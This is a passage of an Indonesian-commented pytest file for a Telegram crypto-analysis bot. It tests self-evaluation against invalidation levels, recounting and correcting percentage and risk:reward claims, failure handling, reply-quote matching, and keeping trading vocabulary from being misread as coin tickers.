    try:
        e = bot.evaluasi_diri(chat, '{"harga_usd": 190}')
        assert "LEVEL INVALIDASI TERTEMBUS" in e
        assert "198" in e and "190" in e
        assert "di awal jawaban" in e
        # Masih di atas level: cukup dilaporkan sebagai perubahan harga.
        e2 = bot.evaluasi_diri(chat, '{"harga_usd": 205}')
        assert "INVALIDASI TERTEMBUS" not in e2 and "Harga berubah" in e2
    finally:
        pulih()


def test_evaluasi_diam_kalau_tidak_ada_yang_berubah():
    """Blok ini dibayar tokennya tiap giliran kalau selalu muncul. Gerak di bawah ambang
    adalah derau harian biasa, bukan bahan evaluasi."""
    chat, pulih = _pasang_kunci(_BAL)
    try:
        assert bot.evaluasi_diri(chat, '{"harga_usd": 216}') == ""
        assert bot.evaluasi_diri(chat, '{"mcap_usd": 999}') == ""
        assert bot.evaluasi_diri(chat, "") == ""
        assert bot.evaluasi_diri(None, '{"harga_usd": 190}') == ""
    finally:
        pulih()
    bot._muat_riwayat = lambda: []
    assert bot.evaluasi_diri("1", '{"harga_usd": 190}') == ""


def test_evaluasi_diam_kalau_angkanya_tidak_masuk_akal():
    """"4.399" bisa berarti 4399 (ribuan) atau 4,399 (desimal). Salah menebaknya melahirkan
    klaim "harga anjlok 99%" yang tidak pernah terjadi — lebih baik DIAM."""
    chat, pulih = _pasang_kunci(_BAL)
    try:
        assert bot.evaluasi_diri(chat, '{"harga_usd": 2.1}') == ""
        assert bot.evaluasi_diri(chat, '{"harga_usd": 9999}') == ""
    finally:
        pulih()


def test_angka_id_membaca_format_indonesia():
    assert bot._angka_id("78.412") == 78412.0
    assert bot._angka_id("214,50") == 214.5
    assert bot._angka_id("1.864,32") == 1864.32
    assert bot._angka_id("0.002551") == 0.002551
    assert bot._angka_id("bukan angka") is None


def test_level_invalidasi_tertangkap_dari_frasa_wajar():
    """Bug di kode lama: pola menuntut angkanya menempel langsung setelah kata
    "invalidasi", padahal frasa yang dipakai prompt ini SENDIRI adalah "invalidasi di
    bawah $198". Levelnya tidak pernah tersimpan, jadi evaluasinya mustahil jalan."""
    for teks in ("Invalidasi di bawah $198", "invalidasi di bawah 198",
                 "Invalidasi: close harian di bawah $198", "Invalid $198"):
        assert "invalid=198" in bot.angka_kunci(teks), teks
    assert not [x for x in bot.angka_kunci("tidak ada level disebut") if "invalid" in x]


def test_evaluasi_masuk_prompt_saat_ada_brief():
    chat, pulih = _pasang_kunci(_BAL)
    try:
        p = bot.build_chat_prompt("gimana sol sekarang", chat_id=chat,
                                  brief='{"harga_usd": 190}')
        assert "EVALUASI DIRI" in p and "LEVEL INVALIDASI TERTEMBUS" in p
        # Tanpa brief tidak ada yang bisa dibandingkan — jangan mengarang evaluasi.
        assert "EVALUASI DIRI" not in bot.build_chat_prompt("gimana sol sekarang",
                                                            chat_id=chat)
    finally:
        pulih()


# ------------------------- salah hitung: dihitung ULANG oleh kode

@pytest.mark.parametrize("body,salah", [
    ("SOL bergerak dari $214 ke $232, naik 12% dalam sepekan.", True),
    ("SOL bergerak dari $214 ke $232, naik 8,4% dalam sepekan.", False),
    ("BTC turun dari 80.000 ke 78.000, turun 2,5%.", False),
    ("BTC turun dari 80.000 ke 72.000, turun 2,5%.", True),
    ("Target dari 0,0025 ke 0,0030 (naik 20%).", False),
    ("Harganya naik 12% pekan ini.", False),          # tak bisa diaudit, jangan menuduh
])
def test_klaim_persentase_dihitung_ulang(body, salah):
    """Salah hitung paling mudah lolos justru karena angkanya terlihat otoritatif —
    tidak ada yang menghitung ulang "dari 214 ke 232 (naik 12%)", dan model pun tidak."""
    assert bool(bot.audit_hitung(body)) is salah, bot.audit_hitung(body)


def test_rasio_yang_ditulis_dibandingkan_dengan_yang_dihitung():
    """analisa.md mewajibkan R:R minimal 1:2, dan menulis "1:2" jauh lebih mudah daripada
    menyusun level yang benar-benar memberikannya."""
    imb = {"rasio_imbalan_risiko": 1.12}
    assert bot.audit_hitung("Entry 214, target 232, stop 198. R:R 1:2.", imb)
    assert bot.audit_hitung("RR 2.0 menurutku", imb)
    # Yang jujur menyebut angkanya TIDAK ditandai.
    assert not bot.audit_hitung("Setup ini R:R 1,1 — tipis.", imb)
    # Tanpa hasil hitung R:R, tidak ada yang bisa dibandingkan.
    assert not bot.audit_hitung("R:R 1:2.", None)


def test_salah_hitung_didahulukan_di_peringatan():
    """Vonis lain menilai mutu data atau mutu saran; yang ini menyatakan angkanya SALAH,
    dihitung ulang kode dari angka yang ditulis balasan itu sendiri."""
    h = bot.audit_hitung("SOL dari $214 ke $232, naik 12%.")
    imb = {"di_bawah_ambang": True, "rasio_imbalan_risiko": 0.3, "perlu_benar_persen": 77,
           "risiko_persen": 7.5, "imbalan_persen": 2.2}
    pesan = bot.peringatan_audit("BURUK", "sumber tidak jelas", "KEDALUWARSA",
                                 imb, None, None, h)
    assert "SALAH HITUNG" in pesan, pesan
    # Tanpa temuan hitung, vonis lain tetap jalan seperti sebelumnya.
    tanpa = bot.peringatan_audit("BURUK", "", "OK", imb, None, None, [])
    assert tanpa and "SALAH HITUNG" not in tanpa


def test_audit_hitung_dipanggil_di_jalur_kirim():
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "hitung = audit_hitung(body, imbalan)" in src
    assert "peringatan_audit(jejak, asal, kesegaran, imbalan, outlook, keyakinan,\n" in src
    assert "[audit] SALAH HITUNG" in src


def test_salah_hitung_dibetulkan_bukan_cuma_diperingatkan():
    """Menempelkan "salah hitung" di bawah jawaban tidak memperbaiki apa pun: user tetap
    menerima angka yang salah dan sekarang harus menghitung sendiri mana yang benar.
    Koreksinya diverifikasi — kalau perbaikannya sendiri tidak lolos hitung ulang, jawaban
    ASLI yang dipakai, karena perbaikan yang tidak terbukti lebih buruk daripada peringatan
    yang jujur."""
    import shutil as _sh
    import subprocess as _sp
    which_asli, run_asli = _sh.which, _sp.run
    _sh.which = lambda x: "/usr/bin/claude"
    # Arah yang salah: kode sengaja TIDAK menukarnya sendiri (kesimpulan ikut berubah),
    # jadi ini justru kasus yang masih milik model.
    salah = "SOL bergerak dari $232 ke $214, naik 8% sepekan. Kesimpulan: TUNGGU DULU."
    benar = "SOL bergerak dari $232 ke $214, turun 7,8% sepekan. Kesimpulan: TUNGGU DULU."

    class _R:
        def __init__(self, rc, out):
            self.returncode, self.stdout, self.stderr = rc, out, ""

    def pasang(rc, out):
        def f(cmd, **k):
            return _R(rc, out)
        _sp.run = f

    try:
        temuan = bot.audit_hitung(salah)
        assert temuan, "fixture harus memang salah"
        # Berhasil dibetulkan -> jawaban BARU dipakai, tidak ada sisa temuan.
        pasang(0, benar)
        baru, sisa = bot.perbaiki_hitung(salah, temuan)
        assert sisa == [] and "turun 7,8%" in baru
        # Gagal membetulkan / terpotong / error -> jawaban ASLI dipakai apa adanya.
        for rc, out in ((0, salah), (0, "SOL"), (1, "")):
            baru, sisa = bot.perbaiki_hitung(salah, temuan)
            pasang(rc, out)
            baru, sisa = bot.perbaiki_hitung(salah, temuan)
            assert baru == salah and sisa, (rc, out)
        # Tanpa temuan, tidak ada panggilan model sama sekali.
        dipanggil = []
        _sp.run = lambda cmd, **k: (dipanggil.append(1), _R(0, benar))[1]
        assert bot.perbaiki_hitung(salah, []) == (salah, [])
        assert not dipanggil
    finally:
        _sh.which, _sp.run = which_asli, run_asli


def test_perbaikan_dipanggil_sebelum_peringatan():
    """Urutannya menentukan: dibetulkan DULU, dan peringatan hanya dipakai kalau
    perbaikannya sendiri tidak lolos hitung ulang."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("hitung = audit_hitung(body, imbalan)")
    j = src.index("catatan = peringatan_audit(", i)
    antara = src[i:j]
    assert "perbaiki_hitung(body, hitung, imbalan=imbalan)" in antara, \
        "perbaikan harus sebelum peringatan, dan membawa level untuk rasio R:R"
    assert "imbalan = audit_imbalan(body, brief)" in antara, "level bisa ikut berubah"


def test_evaluasi_meninggalkan_jejak_di_log():
    """"Benar-benar dilakukan" harus bisa dibuktikan dari log produksi, bukan dipercayai."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "[evaluasi]" in src
    assert "[audit] SALAH HITUNG" in src
    assert "[audit] salah hitung DIBETULKAN" in src
    assert "[audit] perbaikan hitung TIDAK menyelesaikan" in src


@pytest.mark.parametrize("teks,salah", [
    # Kata skala dulu memutus regexnya: kalimat-kalimat ini tidak pernah diperiksa
    # sama sekali, jadi yang keliru pun lolos karena tak terbaca — bukan karena benar.
    ("TVL dari $16,9 miliar ke $18,4 miliar, naik 25%.", True),
    ("TVL dari $16,9 miliar ke $18,4 miliar, naik 8,9%.", False),
    ("Volume dari 950 juta ke 1,2 miliar, naik 26%.", False),
    ("Volume dari 950 juta ke 1,2 miliar, naik 5%.", True),
    ("Kapitalisasi dari 2,1 triliun ke 2,4 triliun, naik 14,3%.", False),
    ("Supply dari 18 ribu ke 21 ribu, naik 16,7%.", False),
    ("Turun dari $1,2 miliar ke $850 juta, sekitar -29,2%.", False),
    ("Turun dari $1,2 miliar ke $850 juta, sekitar -60%.", True),
    ("TVL from $16.9 billion to $18.4 billion, up 25%.", True),
    # Skala timpang: rasionya mustahil, jadi lebih baik DIAM daripada menuduh keliru.
    ("TVL dari 16,9 ke 18,4 miliar, naik 8,9%.", False),
])
def test_audit_hitung_membaca_kata_skala(teks, salah):
    assert bool(bot.audit_hitung(teks)) is salah, bot.audit_hitung(teks)


def test_perbaikan_tidak_boleh_menghapus_panggilan():
    """Jejak rekam harus selamat.

    rapor.py menarik BIAS/Harga/Invalidasi/Target dari teks balasan untuk dinilai
    belakangan. Perbaikan yang menulis ulang jawaban bisa membuang baris itu sambil
    tetap lolos pagar panjang dan hitung ulang — panggilannya lalu lenyap dari jejak
    rekam, tidak pernah terbukti benar maupun salah. Diuji: dulu DITERIMA.
    """
    import shutil as _sh
    import subprocess as _sp
    which_asli, run_asli = _sh.which, _sp.run
    _sh.which = lambda x: "/usr/bin/claude"

    class _R:
        def __init__(self, out):
            self.returncode, self.stdout, self.stderr = 0, out, ""

    isi = "Konteksnya begini. " * 25
    asli = ("BIAS SPOT: AKUMULASI\nHarga $214,50\nInvalidasi $198\n"
            "Target: $232 / $248\n\n" + isi
            + "\nSOL bergerak dari $232 ke $214, naik 8% sepekan.\n")
    benar = asli.replace("naik 8%", "turun 7,8%")
    try:
        assert rapor.urai_panggilan(asli), "prasyarat: aslinya memang bisa dinilai"
        temuan = bot.audit_hitung(asli)
        assert temuan, "prasyarat: ada salah hitung untuk dibetulkan"
        for nama, keluaran, diterima in [
            # Panjang cukup dan hitungnya sudah benar, tapi baris panggilan raib.
            ("baris panggilan hilang",
             isi + "\nSOL dari $232 ke $214, turun 7,8%.\n", False),
            # Membetulkan persen tidak boleh mengubah kesimpulannya.
            ("bias ikut berubah", benar.replace("AKUMULASI", "HINDARI"), False),
            ("angka saja yang dibetulkan", benar, True),
        ]:
            _sp.run = lambda cmd, _o=keluaran, **k: _R(_o)
            baru, sisa = bot.perbaiki_hitung(asli, temuan)
            assert (baru != asli) is diterima, nama
            p = rapor.urai_panggilan(baru)
            assert p and p["bias"] == "AKUMULASI", nama + ": panggilan hilang/berubah"
            assert sisa == ([] if diterima else temuan), nama
    finally:
        _sh.which, _sp.run = which_asli, run_asli



def test_modul_stdlib_yang_dipakai_harus_diimpor():
    """Modul yang dipakai tapi tidak diimpor hanya meledak saat baris itu benar-benar
    dijalankan — dan yang jarang dijalankan justru penanganan error.

    derivatif.py memakai sys.stderr di dalam `except OSError` tanpa `import sys`: penanganan
    yang ditulis supaya kegagalan terlihat malah melempar NameError dan menjatuhkan
    penulisan arsip. Impor tak terpakai tidak diperiksa di sini — itu kerapian, bukan cacat.
    """
    import ast
    import glob
    import io
    dicek = ("sys", "os", "re", "json", "time", "math", "random", "subprocess",
             "shutil", "difflib", "hashlib", "urllib")
    salah = []
    for f in sorted(glob.glob(os.path.join(AKAR, "cloud", "*.py"))):
        pohon = ast.parse(io.open(f, encoding="utf-8").read())
        terimpor, dipakai = set(), set()
        for n in ast.walk(pohon):
            if isinstance(n, ast.Import):
                for a in n.names:
                    terimpor.add((a.asname or a.name).split(".")[0])
            elif isinstance(n, ast.ImportFrom) and n.level == 0 and n.module:
                terimpor.add(n.module.split(".")[0])
            elif isinstance(n, ast.Attribute) and isinstance(n.value, ast.Name):
                dipakai.add(n.value.id)
        for m in sorted(dipakai & set(dicek) - terimpor):
            salah.append(os.path.basename(f) + " memakai " + m + ". tanpa mengimpornya")
    assert not salah, "\n".join(salah)



def test_kegagalan_tidak_disimpan_sebagai_giliran_percakapan():
    """Kehabisan kuota tidak boleh meninggalkan jejak apa pun selain kabar ke user.

    Run 33767039819 kena "You've hit your session limit". Pesan errornya tersimpan sebagai
    balasan sungguhan, jadi giliran berikutnya mewarisi "❌ Claude gagal (exit 1)" sebagai
    balasan saya sendiri — konteks menyesatkan, token terbuang, dan angka_kunci kosong
    memutus rantai evaluasi_diri.
    """
    import tempfile
    kirim, riwayat = [], []
    tmp = tempfile.mkdtemp()
    asli = (bot.send_message, bot.simpan_riwayat, bot.run_claude,
            os.environ.get("BERKAS_GAGAL"), bot.JEJAK_PATH)
    os.environ["BERKAS_GAGAL"] = os.path.join(tmp, "gagal.txt")
    # Jejak dedup diarahkan ke tmp: tanpa ini tes menimpa cloud/data/diproses.json
    # milik produksi — state yang nanti ikut ter-commit.
    bot.JEJAK_PATH = os.path.join(tmp, "diproses.json")
    bot.send_message = lambda t, c, body: (kirim.append(body), True)[1]
    bot.simpan_riwayat = lambda c, p_, b_: riwayat.append((p_, b_))
    try:
        # Teksnya dibedakan: pesan identik ditahan pencegah dispatch-ganda. Keduanya
        # sengaja DI LUAR kosakata pasar — teks bernuansa aset memicu pipeline data
        # sungguhan (jaringan, ~8 menit) dan menulisi cache di cloud/data/.
        for teks, keluaran, err in [("jadi kesimpulannya apa?", "", "Claude gagal (exit 1)."),
                                    ("lanjutkan yang tadi ya", "", None)]:
            kirim.clear(); riwayat.clear()
            try:
                os.remove(os.environ["BERKAS_GAGAL"])
            except OSError:
                pass
            bot.run_claude = lambda *a, _k=keluaran, _e=err, **kw: (_k, _e)
            bot.process("token-palsu", 12345, teks)
            assert kirim and kirim[0].startswith("❌"), "user tetap harus dikabari"
            assert not riwayat, "kegagalan tidak boleh jadi giliran percakapan"
            assert os.path.exists(os.environ["BERKAS_GAGAL"]), "penanda gagal wajib ada"
    finally:
        bot.send_message, bot.simpan_riwayat, bot.run_claude = asli[:3]
        bot.JEJAK_PATH = asli[4]
        if asli[3] is None:
            os.environ.pop("BERKAS_GAGAL", None)
        else:
            os.environ["BERKAS_GAGAL"] = asli[3]


def test_batas_telegram_tidak_maju_saat_jawaban_gagal():
    """Gerbangnya tidak boleh cuma outcome langkah.

    bot_oneshot.py menangkap kegagalan model, mengirimkannya sebagai pesan, lalu keluar 0 —
    outcome-nya 'success' persis seperti run yang berhasil. Kalau penanda batas ikut maju,
    jendela dua bulan isi grup hangus sementara user cuma memegang pesan error, dan tidak
    ada cara mengambilnya kembali.
    """
    import io as _io
    wf = _io.open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                  encoding="utf-8").read()
    i = wf.index("Berlakukan penanda batas baca Telegram")
    j = wf.index("- name:", wf.index("run: |", i))
    langkah = wf[i:j]
    assert "gagal.txt" in langkah, "promosi batas harus memeriksa penanda gagal"
    assert langkah.index("gagal.txt") < langkah.index("mv cloud/data/tg_batas_calon.json"),         "penanda gagal harus diperiksa SEBELUM penanda dipindahkan"
    assert "BERKAS_GAGAL:" in wf, "path penanda harus diberikan ke langkah yang menjalankan bot"


def test_percakapan_tersimpan_bebas_pesan_gagal():
    """Yang sudah terlanjur tersimpan ikut dibersihkan, bukan cuma dicegah ke depan."""
    import io as _io
    import json as _json
    d = _json.load(_io.open(os.path.join(AKAR, "cloud", "data", "percakapan.json"),
                            encoding="utf-8"))
    racun = [e for e in d if str(e.get("balasan", "")).lstrip().startswith("❌")]
    assert not racun, "masih ada giliran berisi pesan gagal: " + str(racun)[:200]


def _riwayat_campur(bot_, chat="9"):
    """Dua topik lama (SOL, ONDO) + satu topik yang sedang berjalan (BTC)."""
    import time as _t
    hari, now = 86400, _t.time()
    return [
        dict(chat=bot_._id_chat(chat), waktu=now - 20 * hari, waktu_utc="x",
             pesan="analisa SOL gimana?",
             balasan="BIAS SPOT: AKUMULASI. SOL di $214, invalidasi $198, target $232.",
             angka_kunci=["sol=214"]),
        dict(chat=bot_._id_chat(chat), waktu=now - 20 * hari + 60, waktu_utc="x",
             pesan="kenapa akumulasi?",
             balasan="Karena SOL menahan support $198 dua kali.", angka_kunci=[]),
        dict(chat=bot_._id_chat(chat), waktu=now - 25 * hari, waktu_utc="x",
             pesan="tolong pantau ONDO, saya masuk di 0,72",
             balasan="Dicatat. ONDO di 0,72, struktur H4 masih naik.",
             angka_kunci=["ondo=0.72"]),
        dict(chat=bot_._id_chat(chat), waktu=now - 600, waktu_utc="x",
             pesan="btc hari ini?", balasan="BTC $78.000, range sempit.",
             angka_kunci=["btc=78000"]),
    ]


def test_balasan_membuka_topik_lama_walau_topiknya_sudah_beda():
    """Membalas sebuah pesan adalah penunjukan EKSPLISIT.

    Tanpa ini, topik 20 hari lalu tidak mungkin terbawa: jendela biasa 6 jam, dan benang
    yang sedang berjalan membahas aset lain. Justru melompat ke topik lain itulah gunanya,
    jadi aturan "topik berbeda -> abaikan konteks" tidak boleh berlaku di jalur ini.
    """
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: _riwayat_campur(bot)
    try:
        tanpa = bot.konteks_percakapan("9", pesan="menurutmu masih bisa naik?")
        assert "SOL" not in tanpa, "prasyarat: tanpa balasan, topik lama memang tak terbawa"

        balas = {"teks": "BIAS SPOT: AKUMULASI. SOL di $214, invalidasi $198, target $232.",
                 "dari_bot": True}
        dengan = bot.konteks_percakapan("9", pesan="menurutmu masih bisa naik?", balas=balas)
        assert "SOL" in dengan and "TOPIK LAMA YANG DIBUKA ULANG" in dengan
        # Benangnya ikut, bukan satu giliran lepas.
        assert "kenapa akumulasi" in dengan
        # Tapi topik lain yang sama-sama lama TIDAK ikut terseret.
        assert "ONDO" not in dengan
        # Dan instruksi yang membatalkan fitur ini tidak boleh muncul.
        assert "topik BARU, ABAIKAN konteks ini" not in dengan
    finally:
        bot._muat_riwayat = asli


@pytest.mark.parametrize("nama,balas,ketemu", [
    ("balasan ke pesan user sendiri",
     {"teks": "tolong pantau ONDO, saya masuk di 0,72", "dari_bot": False}, True),
    ("kutipan sebagian dari balasan panjang",
     {"teks": "ONDO di 0,72, struktur H4", "dari_bot": True, "disorot": True}, True),
    ("pesan di luar arsip",
     {"teks": "waktu itu kamu bilang LINK akan retest 11,20 dulu", "dari_bot": True}, False),
])
def test_pencocokan_balasan(nama, balas, ketemu):
    """Dicocokkan KODE, bukan ditanyakan ke model — dan kalau tidak yakin, dikatakan.

    Balasan disimpan terpangkas (awal + akhir) dan pesan panjang dikirim terpecah per
    3.900 karakter, jadi yang dikutip user bisa potongan yang tidak utuh ada di arsip.
    """
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: _riwayat_campur(bot)
    try:
        k = bot.konteks_percakapan("9", pesan="gimana sekarang?", balas=balas)
        if ketemu:
            assert "ONDO" in k and "TOPIK LAMA YANG DIBUKA ULANG" in k, nama
        else:
            # Tidak ketemu -> mengaku, bukan menjawab dari giliran terdekat seolah itu
            # yang dimaksud.
            assert "CATATANNYA TIDAK ADA" in k and "JANGAN mengarang" in k, nama
    finally:
        bot._muat_riwayat = asli


def test_kutipan_terlalu_pendek_dilewati_diam_diam():
    """"ok" cocok ke mana-mana. Menebak dari situ lebih buruk daripada mengaku tidak tahu,
    dan mengumumkan "ada rujukan tak ketemu" sambil menyodorkan kata "ok" cuma boros."""
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: _riwayat_campur(bot)
    try:
        k = bot.konteks_percakapan("9", pesan="gimana?", balas={"teks": "ok", "dari_bot": True})
        assert "CATATANNYA TIDAK ADA" not in k and "TOPIK LAMA" not in k
    finally:
        bot._muat_riwayat = asli


def test_balasan_terbaca_dari_update_telegram():
    """reply_to_message dulu diabaikan sepenuhnya, jadi tidak ada yang bisa dipanggil."""
    def upd(msg):
        return [{"update_id": 1, "message": dict(msg, chat={"id": 9})}]

    biasa = bot.actionable_messages(upd({"text": "gimana?"}), {"9"})
    assert biasa[0][4] is None

    ada = bot.actionable_messages(upd({
        "text": "gimana sekarang?",
        "reply_to_message": {"text": "SOL di $214, invalidasi $198", "from": {"is_bot": True}},
    }), {"9"})[0][4]
    assert ada["teks"].startswith("SOL di $214") and ada["dari_bot"] is True

    # quote (Bot API 7.0): kalau user MENYOROT sebagian, bagian ITU yang ia maksud.
    sorot = bot.actionable_messages(upd({
        "text": "ini maksudnya?",
        "quote": {"text": "invalidasi $198"},
        "reply_to_message": {"text": "SOL di $214, invalidasi $198", "from": {"is_bot": True}},
    }), {"9"})[0][4]
    assert sorot["teks"] == "invalidasi $198" and sorot["disorot"] is True


def test_kutipan_ikut_sidik_anti_duplikat():
    """Membalas DUA pesan lama berbeda dengan teks yang sama ("lanjutkan yang ini")
    menghasilkan sidik identik tanpa ini — yang kedua dilewati diam-diam sebagai
    duplikat padahal maksudnya lain sama sekali."""
    a = bot._sidik("9", "lanjutkan yang ini", None, {"teks": "soal SOL kemarin"})
    b_ = bot._sidik("9", "lanjutkan yang ini", None, {"teks": "soal ONDO minggu lalu"})
    assert a != b_
    # Tanpa balasan, perilakunya tidak berubah.
    assert bot._sidik("9", "halo", None) == bot._sidik("9", "halo", None, None)


def test_pencocokan_balasan_tidak_dikerjakan_dua_kali():
    """konteks_percakapan() dipanggil DUA KALI untuk satu giliran chat — sekali menimbang
    bobot, sekali merakit prompt. Tanpa ingatan antar-panggilan, seluruh pencocokan
    dikerjakan dua kali di jalur kritis: terukur 3,2 detik sekali jalan pada arsip penuh
    dengan kutipan sepanjang satu potongan Telegram, jadi 6,5 detik."""
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: _riwayat_campur(bot)
    bot._COCOK_CACHE.clear()
    balas = {"teks": "tolong pantau ONDO, saya masuk di 0,72", "dari_bot": False}
    try:
        a = bot.cocok_kutipan(_riwayat_campur(bot), balas)
        assert bot._COCOK_CACHE, "hasil pencocokan harus diingat"
        b_ = bot.cocok_kutipan(_riwayat_campur(bot), balas)
        assert a == b_, "hasil dari cache harus sama persis"
    finally:
        bot._muat_riwayat = asli
        bot._COCOK_CACHE.clear()


def test_kutipan_panjang_tetap_cocok_lewat_tahap_sama_persis():
    """Tahap kemiripan dibatasi KUTIPAN_BANDING_MAKS demi kecepatan. Kecocokan NYATA yang
    letaknya di luar batas itu harus tetap tertangkap oleh tahap sama-persis — kalau tidak,
    penghematan waktu dibayar dengan ingatan yang hilang."""
    import time as _t
    tersimpan = "ONDO di 0,72, struktur H4 masih naik dan volume menopang."
    kutipan = ("basa-basi pembuka. " * 120) + tersimpan
    assert kutipan.index(tersimpan) > bot.KUTIPAN_BANDING_MAKS, "prasyarat: di luar batas"
    riwayat = [dict(chat=bot._id_chat("9"), waktu=_t.time() - 600, waktu_utc="x",
                    pesan="pantau ONDO", balasan=tersimpan, angka_kunci=[])]
    bot._COCOK_CACHE.clear()
    idx, skor = bot.cocok_kutipan(riwayat, {"teks": kutipan, "dari_bot": True})
    bot._COCOK_CACHE.clear()
    assert idx == 0 and skor >= 0.99


@pytest.mark.parametrize("teks", [
    # Kejadian nyata: pertanyaan LANJUTAN tentang BTC dijawab dengan analisa koin SHORT
    # (market cap $97 juta) lengkap dengan grafiknya, dan tidak ada satu pun tanda bahwa
    # asetnya sudah berganti. Kata "short term" yang jadi tickernya.
    "saya melihat adanya koreksi untuk short term selama beberapa hari kedepan, "
    "bagaimana pandanganmu?",
    "koreksi untuk short term",
    "mau long atau short?",
    "top 10 koin apa",
    "hold dulu ya",
    "stop loss di mana",
    "entry di zona mana",
    "ini pump besar",
    # "nya" ditulis terpisah adalah koin NYA yang benar-benar ada — dan polanya muncul
    # di hampir setiap kalimat bahasa Indonesia.
    "trend nya gimana",
    "volume nya kecil",
    "harga nya berapa",
    # Ticker yang juga kata biasa, dipakai sebagai kata biasa.
    "target sudah near",
    "cek link nya dong",
])
def test_kosakata_trading_bukan_ticker(teks):
    """Kata yang paling sering muncul di percakapan pasar justru banyak yang jadi token
    sungguhan di CoinGecko. Salah menariknya bukan sekadar meleset: seluruh brief berisi
    aset lain, dan audit keterlacakan ikut membenarkannya."""
    assert bot.aset_dari_pesan(teks, dalam=True)[1] is None, bot.aset_dari_pesan(teks, dalam=True)


@pytest.mark.parametrize("teks,simbol", [
    # Penyebutan yang DISENGAJA harus tetap tertangkap — pagar di atas tidak boleh
    # membuat koin yang benar-benar ditanyakan jadi ikut hilang.
    ("analisa NEAR dong", "NEAR"),
    ("harga near sekarang berapa", "NEAR"),   # didahului kata penanda
    ("$LINK gimana", "LINK"),
    ("analisa link", "LINK"),
    ("analisa BTC", "BTC"),
    ("prospek SOL", "SOL"),
    ("gimana ETH hari ini", "ETH"),
])
def test_penyebutan_koin_yang_disengaja_tetap_tertangkap(teks, simbol):
    assert bot.aset_dari_pesan(teks, dalam=True)[1] == simbol


def test_ticker_ambigu_menuntut_tanda_disengaja():
    """LINK dan NEAR koin besar sungguhan, jadi tidak bisa sekadar dibuang seperti kata
    trading. Yang dituntut TANDA: huruf besar, awalan $, atau kata penanda di depannya.
    Aturan ini harus berlaku di KEDUA jalur — daftar ticker dan pencarian dalam — karena
    "target sudah near" dulu lolos gerbang pertama lalu ditangkap lagi oleh yang kedua."""
    assert bot._TICKER_AMBIGU, "daftarnya tidak boleh kosong"
    assert not bot._disengaja_sebagai_koin("target sudah near", "NEAR")
    assert bot._disengaja_sebagai_koin("analisa NEAR", "NEAR")
    assert bot._disengaja_sebagai_koin("harga near berapa", "NEAR")
    assert bot._disengaja_sebagai_koin("$near gimana", "NEAR")
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert src.count("_TICKER_AMBIGU and not _disengaja_sebagai_koin") == 2,         "pagarnya harus dipasang di daftar ticker DAN di pencarian dalam"


def _riwayat_btc(bot_, chat="9", umur=1800):
    import time as _t
    return [dict(chat=bot_._id_chat(chat), waktu=_t.time() - umur, waktu_utc="x",
                 pesan="btc berpotensi naik sampai berapa?",
                 balasan="BTC sekarang $81.150.", angka_kunci=["btc=81150"])]


@pytest.mark.parametrize("nama,simbol,teks,lanjut,ada_judul", [
    # Aset DITEBAK dan berbeda dari yang sedang dibahas: inilah kasus yang dulu lewat
    # tanpa jejak sama sekali.
    ("ditebak, beda dari sebelumnya", "SHORT", "koreksi untuk short term", False, True),
    ("ditebak lewat kata fungsi", "NYA", "trend nya gimana", False, True),
    ("ticker ambigu sebagai kata biasa", "NEAR", "target sudah near", False, True),
    # Dilanjutkan dari giliran lalu: tetap diberi tahu, tapi kalimatnya beda — "aku
    # melanjutkan topik kita" bukan hal yang sama dengan "aku menyimpulkan sendiri".
    ("dilanjutkan dari giliran lalu", "BTC", "bagaimana pandanganmu?", True, True),
    # User menyebut sendiri -> judulnya cuma kebisingan.
    ("user menyebut ticker", "BTC", "analisa BTC dong", False, False),
    ("user menyebut nama panjang", "BTC", "bitcoin gimana?", False, False),
    ("user menyebut NEAR disengaja", "NEAR", "analisa NEAR", False, False),
])
def test_judul_aset_muncul_tepat_saat_dibutuhkan(nama, simbol, teks, lanjut, ada_judul):
    """Jawaban wajib menyebut aset mana yang dibahas — ditempel KODE, bukan diminta ke
    model. Saat "short term" dibaca sebagai koin SHORT, jawabannya tidak pernah menyebut
    koin apa pun; satu-satunya petunjuk cuma tautan /coins/short di kaki sumber."""
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: _riwayat_btc(bot)
    try:
        j = bot.judul_aset(simbol, teks, "9", asal=("lanjut" if lanjut else None))
        assert bool(j) is ada_judul, f"{nama}: {j!r}"
        if ada_judul:
            assert simbol in j, nama
            if lanjut:
                assert "dilanjutkan" in j.lower(), nama
            else:
                assert "BTC" in j, f"{nama}: harus menyebut aset sebelumnya"
    finally:
        bot._muat_riwayat = asli


def test_kata_biasa_di_pesan_bukan_penyebutan_aset():
    """"koreksi untuk short term" memuat kata "short" PERSIS KARENA user tidak sedang
    membicarakan koin SHORT. Menganggapnya penyebutan akan menelan judulnya tepat pada
    kasus yang paling membutuhkannya."""
    assert not bot._disebut_di_pesan("koreksi untuk short term", "SHORT")
    assert not bot._disebut_di_pesan("target sudah near", "NEAR")
    assert bot._disebut_di_pesan("analisa NEAR sekarang", "NEAR")
    assert bot._disebut_di_pesan("harga near berapa", "NEAR")
    assert bot._disebut_di_pesan("analisa BTC", "BTC")
    assert bot._disebut_di_pesan("bitcoin gimana", "BTC")   # nama panjang


def test_aset_dilanjutkan_dari_giliran_sebelumnya():
    """Pesan lanjutan sering tidak menyebut asetnya lagi. Tanpa ini brief-nya kosong —
    dan kekosongan itu dulu diisi tebakan dari kata dalam kalimat."""
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: _riwayat_btc(bot)
    try:
        assert bot._simbol_terakhir("9") == "BTC"
        # Lebih tua dari jendela 6 jam -> tidak dibawa; topiknya sudah lain.
        bot._muat_riwayat = lambda: _riwayat_btc(bot, umur=bot.RIWAYAT_UMUR + 60)
        assert bot._simbol_terakhir("9") is None
        bot._muat_riwayat = lambda: _riwayat_btc(bot)
        assert bot.aset_warisan("menurutmu masih bisa naik?", "9") == ("crypto", "BTC", "lanjut")
